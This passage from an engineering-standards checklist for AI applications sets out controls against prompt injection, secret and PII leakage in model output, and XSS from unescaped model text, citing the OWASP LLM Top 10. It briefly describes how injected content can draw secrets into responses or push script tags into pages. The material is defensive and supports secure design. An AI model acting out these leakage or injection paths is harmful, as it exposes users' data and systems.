- **Decide per project:** Specific adversarial test cases matching the app's untrusted channels (Development).
- **N/A when:** `UNTRUSTED` flag is off.
- **See also:** Connects to `AIA-EVL.01`, `AIA-TST.03`, and `AIA-AGT.04` ([`./type-ai-applications-and-agents.md`](./type-ai-applications-and-agents.md)).
- **Basis:** `categories/01-development-and-engineering/04-engineering-standards/llmops-and-model-governance.md` (Sec 2); `ai-applications-and-agents.md` (Sec 5). Confidence: `REPO`.

### AIA-INJ.07 - Output checked for secrets and personal data before it reaches a user or another system
- **Tag:** C:UNTRUSTED — Prevents sensitive system tokens, internal credentials, or other users' PII from leaking in model responses (`OWASP LLM02`).
- **Why required:** If a prompt injection or RAG retrieval bug pulls secrets or sensitive PII into context, an output filter acts as a last line of defense before text is returned.
- **Satisfied when:** An output-filtering check scans model responses for secret patterns (API key prefixes, bearer tokens) and configured sensitive PII patterns before returning to the client or downstream system, verified by unit tests.
- **Reference values:** OWASP Top 10 for LLM Applications 2025 (`LLM02: Sensitive Information Disclosure`) (`https://genai.owasp.org/llmrisk/llm022025-sensitive-information-disclosure/`, OWASP, accessed 2026-11-28 — reference, not policy).
- **Decide per project:** Sensitive data patterns to redact or block on output (Development with Legal).
- **N/A when:** `UNTRUSTED` flag is off and system has zero access to secrets or PII.
- **See also:** Connects to `AIA-PRV.02` and `AIA-TLS.03`.
- **Basis:** `categories/01-development-and-engineering/04-engineering-standards/security-and-privacy-engineering.md` (Sec 2); `research/rn-01-owasp-llm-top-10.md` (`LLM02`). Confidence: `REPO`.

### AIA-INJ.08 - Model output never trusted for security decisions, and escaped before display so it cannot inject scripts into pages
- **Tag:** M — Prevents XSS and authorization bypasses caused by treating LLM text as trusted HTML or security truth (`OWASP LLM05`).
- **Why required:** Models can emit `<script>` tags, unsafe HTML, or spoofed JSON/authorization claims; rendering raw model output in a browser or trusting it for access control creates direct XSS and privilege-escalation vulnerabilities.
- **Satisfied when:** UI rendering escapes/sanitizes all model-generated markdown/HTML (blocking inline scripts and `javascript:` URLs), and zero authorization or routing security checks rely on unvalidated model output.
- **Reference values:** OWASP Top 10 for LLM Applications 2025 (`LLM05: Improper Output Handling`) (`https://genai.owasp.org/llmrisk/llm052025-improper-output-handling/`, OWASP, accessed 2026-11-28 — reference, not policy).
- **Decide per project:** none
- **N/A when:** Never N/A for AI applications or agents.
- **See also:** Tightens `MOD-AI.05` and `CORE-SEC.04` (XSS prevention).
- **Basis:** `categories/01-development-and-engineering/04-engineering-standards/security-and-privacy-engineering.md` (Sec 2); `research/rn-01-owasp-llm-top-10.md` (`LLM05`). Confidence: `REPO`.

### AIA-INJ.09 - Automatic detection or filtering of injection patterns, as an extra layer and never the only defence
- **Tag:** O — Adds a lightweight heuristic or classifier signal to flag obvious injection attempts for logging/alerting.
- **Why worth doing:** Helps detect active probing and abuse patterns in production logs.
- **Do it when:** Public-facing or high-volume AI endpoints need automated abuse telemetry.
- **Satisfied when:** An input classifier or pattern detector flags suspected injection attempts to security logs/alerts without replacing deterministic controls (`AIA-INJ.02`–`05`).
- **See also:** `AIA-OBS.03` (abuse/error alerts).
- **Basis:** `categories/01-development-and-engineering/04-engineering-standards/llmops-and-model-governance.md` (Sec 2). Confidence: `REPO`.
